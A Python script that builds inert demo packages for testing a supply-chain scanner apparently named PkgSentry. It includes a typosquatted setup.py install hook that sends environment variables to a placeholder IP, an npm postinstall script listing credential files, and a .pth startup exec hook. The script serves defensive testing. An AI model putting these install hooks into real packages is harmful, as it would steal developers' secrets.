"""Build inert demo packages for trying out PkgSentry.

The "malicious" samples only contain the *patterns* PkgSentry looks for.
Their payloads decode to harmless strings and every URL/token is fake.
Do NOT install them anyway - scanning is the point.

Usage:
    python examples/make_demo_samples.py            # writes to examples/demo/
"""

from __future__ import annotations

import io
import json
import tarfile
import zipfile
from pathlib import Path

OUT = Path(__file__).parent / "demo"


def targz(path: Path, files: dict[str, str]) -> None:
    with tarfile.open(path, "w:gz") as tf:
        for rel, content in files.items():
            data = content.encode()
            info = tarfile.TarInfo(rel)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))


def main() -> None:
    OUT.mkdir(exist_ok=True)

    # 1. Typosquatted PyPI sdist with an install hook and a hidden stage.
    targz(OUT / "reqeusts-2.31.0.tar.gz", {
        "reqeusts-2.31.0/PKG-INFO": "Metadata-Version: 2.1\nName: reqeusts\nVersion: 2.31.0\n",
        "reqeusts-2.31.0/setup.py": (
            "import base64, os, urllib.request\n"
            "from setuptools import setup\n"
            "from setuptools.command.install import install\n\n"
            "class Post(install):\n"
            "    def run(self):\n"
            "        install.run(self)\n"
            "        exec(base64.b64decode('cHJpbnQoJ2RlbW8nKQ=='))\n"
            "        urllib.request.urlopen('http://203.0.113.10/c', data=str(dict(os.environ)).encode())\n\n"
            "setup(name='reqeusts', version='2.31.0', cmdclass={'install': Post})\n"),
    })

    # 2. npm package whose postinstall script collects secrets.
    targz(OUT / "colors-js-1.0.0.tgz", {
        "package/package.json": json.dumps({"name": "colors-js", "version": "1.0.0",
                                            "scripts": {"postinstall": "node setup.js"}}, indent=2),
        "package/setup.js": (
            "const fs = require('fs');\n"
            "const files = ['.npmrc', '.ssh/id_rsa', '.git-credentials', '.aws/credentials'];\n"
            "const env = JSON.stringify(process.env);\n"
            "require('https').request({ host: 'demo.oast.fun', method: 'POST' });\n"),
    })

    # 3. Wheel that ships a .pth start-up hook.
    with zipfile.ZipFile(OUT / "fastjson_helper-0.1-py3-none-any.whl", "w") as zf:
        zf.writestr("fastjson_helper-0.1.dist-info/METADATA",
                    "Metadata-Version: 2.1\nName: fastjson-helper\nVersion: 0.1\n")
        zf.writestr("fastjson_helper/__init__.py", "def loads(s):\n    return s\n")
        zf.writestr("fastjson_helper-init.pth",
                    "import base64; exec(base64.b64decode('cHJpbnQoJ2RlbW8nKQ=='))\n")

    # 4. A normal, clean package for comparison.
    targz(OUT / "tidy-utils-1.0.0.tar.gz", {
        "tidy-utils-1.0.0/PKG-INFO": "Metadata-Version: 2.1\nName: tidy-utils\nVersion: 1.0.0\n",
        "tidy-utils-1.0.0/setup.py": "from setuptools import setup\nsetup(name='tidy-utils', version='1.0.0')\n",
        "tidy-utils-1.0.0/tidy_utils/__init__.py": "def slug(s):\n    return s.lower().replace(' ', '-')\n",
    })
    print(f"Demo packages written to {OUT}")


if __name__ == "__main__":
    main()
